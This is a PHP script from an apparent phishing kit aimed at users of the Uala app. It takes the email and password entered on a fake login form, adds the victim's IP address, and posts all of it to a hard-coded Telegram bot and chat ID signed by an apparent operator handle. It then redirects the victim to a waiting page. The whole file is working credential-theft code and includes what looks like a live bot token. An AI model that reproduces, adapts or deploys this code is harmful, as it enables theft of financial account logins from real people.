<?php
// Configuración del Bot de Telegram
define('BOT_TOKEN', '7945542556:AAGAeGTHrE0i0YTCWqL4FxlwyWT_urry51M');
define('CHAT_ID', '5452961674');  // Reemplaza con tu chat ID

// Verificar que sea una petición POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: index.html');
    exit();
}

// Obtener y sanitizar los datos del formulario
$email = filter_var($_POST['email'] ?? '', FILTER_SANITIZE_EMAIL);
$password = $_POST['password'] ?? '';

// Validar email
if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
    die('Email inválido');
}

// Preparar el mensaje para Telegram
$mensaje = "*Uala Login*\n\n";
$mensaje .= "📧 *Email:* " . $email . "\n";
$mensaje .= "🔑 *Contraseña:* " . $password . "\n";
$mensaje .= "🌐 *IP:* " . $_SERVER['REMOTE_ADDR'] . "\n";
$mensaje .= "━━━━━━━━━━━━━━━\n";
$mensaje .= "@Brknshinexxx";

// Enviar mensaje a Telegram usando cURL
function enviarTelegram($botToken, $chatId, $mensaje) {
    $url = "https://api.telegram.org/bot" . $botToken . "/sendMessage";
    
    $params = [
        'chat_id' => $chatId,
        'text' => $mensaje,
        'parse_mode' => 'Markdown'
    ];
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($params));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    curl_close($ch);
    
    return $result;
}

// Enviar el mensaje
$resultado = enviarTelegram(BOT_TOKEN, CHAT_ID, $mensaje);

// Redirigir después de enviar
header('Location: wait.html');
exit();
?>
